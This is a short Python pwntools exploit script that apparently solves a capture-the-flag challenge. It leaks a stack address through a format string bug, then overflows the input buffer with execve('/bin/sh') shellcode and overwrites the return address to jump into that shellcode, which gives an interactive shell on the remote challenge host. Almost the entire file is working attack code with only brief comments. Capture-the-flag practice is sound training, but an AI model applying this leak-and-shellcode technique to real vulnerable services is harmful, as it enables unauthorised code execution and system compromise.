from pwn import *

# Connect to the instance
conn = remote('chal.fallctf.com', 6005)
# Use process() for local challenge files.
# conn = process('./challenge')

# leak stack address with format string vulnerability
conn.recvuntil(b'> ')
conn.sendline(b'%12$p')
stack_leak = int(conn.recvline().decode().strip().split(' ')[-1], 16)
log.info(f'stack leak: {hex(stack_leak)}')

# calculate input address
input_addr = stack_leak - 0x40
log.info(f'input address: {hex(input_addr)}')

conn.recvuntil(b'> ')

# Send the payload
shellcode = asm("""
	xor rsi,rsi
	push rsi
	mov rdi,0x68732f2f6e69622f
	push rdi
	push rsp
	pop rdi
	push 59
	pop rax
	cdq
	syscall
""", arch='amd64', os='linux')


# shellcode = b"\x48\x31\xf6\x56\x48\xbf\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x57\x54\x5f\x6a\x3b\x58\x99\x0f\x05"

# jump to our shellcode which is at input_addr
conn.sendline(shellcode + b'A'*(56-len(shellcode)) + p64(input_addr))

conn.interactive()